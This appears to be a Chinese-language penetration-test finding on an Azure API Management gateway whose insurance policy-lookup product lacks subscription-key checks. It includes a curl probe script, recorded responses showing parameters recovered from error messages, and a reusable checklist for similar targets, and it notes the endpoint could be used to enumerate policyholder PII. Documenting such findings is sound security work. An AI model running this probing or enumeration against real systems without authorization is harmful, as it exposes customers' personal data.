# Azure APIM 单产品漏配订阅键 → 业务 API 匿名可达 + 逐参数还原契约

## 结论
Azure API Management 按「产品」维度做订阅键校验。某个产品漏配（未 require subscription）时，
网关不拦、直接透传到后端；后端把必填参数校验的业务错误原文回显，可用差分法逐参数还原完整调用契约。

本环境实测对象为保险类保单查询产品，契约四参数：
`poliza` → `ramo` → `producto` → `fechaTransaccion(YYYYMMDD)`

## 复现脚本
```bash
#!/usr/bin/env bash
# 用法: ./apim_unauth_param_contract_probe.sh https://api.example.com
API_HOST="${1:?usage: $0 https://<API_HOST>}"
C=(curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n')

echo "== 0) APIM 指纹 (内置 status 端点, 期望 200 + 0 字节) =="
curl -sS --noproxy '*' -i "${API_HOST}/status-0123456789abcdef" | head -n 12

echo "== 1) 基线：无订阅键请求业务产品 =="
curl -sS --noproxy '*' -i "${API_HOST}/polizas/v1/poliza"

echo "== 2) 逐参数补全（看报错是否前移到下一个参数） =="
for qs in \
  "" \
  "poliza=1" \
  "poliza=1&ramo=1" \
  "poliza=1&ramo=1&producto=1" \
  "poliza=1&ramo=1&producto=1&fechaTransaccion=20261108" ; do
  echo "--- ?${qs}"
  curl -sS --noproxy '*' -i "${API_HOST}/polizas/v1/poliza?${qs}"
  echo
done

echo "== 3) 对照：同实例另一产品（期望 401 missing subscription key） =="
curl -sS --noproxy '*' -i "${API_HOST}/siniestros/v1/siniestro"
```

## 实测回显（客户名已脱敏）
1. `GET /status-0123456789abcdef` → `HTTP/1.1 200 OK`，`Content-Length: 0`，
   响应头 `Request-Context: appId=cid-v1:<REDACTED-UUID>` → 确认 Azure APIM。
2. `GET /polizas/v1/poliza`（无 `Ocp-Apim-Subscription-Key`）
   → `400 {"codigo":400,"descripcion":"Poliza es requerida"}`
3. 逐参数：
   - `?poliza=1` → `"Ramo es requerido"`
   - `?poliza=1&ramo=1` → `"Producto es requerido"`
   - `?poliza=1&ramo=1&producto=1` → `"Fecha Transacción es requerida"`
   - `?poliza=1&ramo=1&producto=1&fechaTransaccion=20261108` → `"El ramo ingresado no corresponde"`
   （最后一步已从「缺参」转为「值域校验」，说明四个参数全部被后端消费，契约还原完成）
4. 对照：`GET /siniestros/v1/siniestro` → `401 {"statusCode":401,"message":"Access denied due to missing subscription key. ..."}`
   （带全 0 假键响应相同）→ 同实例另一产品有订阅键防护，坐实 polizas 是单产品配置遗漏。

## 判定要点
- 「APIM 401/404」= 网关层挡住；「后端业务格式 4xx（codigo/descripcion）」= 已穿透到业务层，才算未授权成立。
- 报错随参数补齐而前移，是参数被消费的强证据；只有最终出现值域错误，才说明契约完整。
- 必须做同实例对照产品，否则无法排除「整台网关都不校验订阅键」。

## 风险与后续
- 该端点可作保单枚举 oracle：还原 `ramo`/`producto` 合法值域后可查询真实保单，
  存在拉取投保人 PII（姓名 / DNI / 地址 / 车辆）的风险。
- 本条仅完成契约还原与鉴权缺陷定性，未拉取真实保单数据；后续枚举须在授权范围内低速进行。

## 二次独立验证（2026-11-08 09:40 UTC，另一任务独立复现）
同一 APIM 实例上由另一个任务从零复测，行为与上文逐字一致（非复用同一批报文）：
- `GET /polizas/v1/poliza` → `400 {"codigo":400,"descripcion":"Poliza es requerida"}`（带 `X-Powered-By: Express`）
- 逐参数：`poliza=1`→`Ramo es requerido`；`+ramo=1`→`Producto es requerido`；`+producto=1`→`Fecha Transacción es requerida`；`+fechaTransaccion=20261108`→`El ramo ingresado no corresponde`
- 阴性对照 `GET /siniestros/v1/siniestro` → `401 Access denied due to missing subscription key`
- 原始报文：`/opt/artex/data/tasks/3/i535apim/s0_status.txt`、`s1_poliza_base.txt`、`s1_siniestro_base.txt`、`s2_param_contract.txt`
结论不变：四次请求即可稳定复现，属单产品漏配订阅键；合法 `ramo`/`producto` 值域本次仍未取得，未拉取真实保单。

## 同类目标快速套用
1. `GET /status-0123456789abcdef` 判 APIM；
2. 从前端 bundle / 同域报价接口里找 `/<product>/v1/<resource>` 形态的基址；
3. 无键打一次，看是网关 401 还是业务 4xx；
4. 业务 4xx 就按报错文案逐参数补齐，最后用同实例另一产品做对照。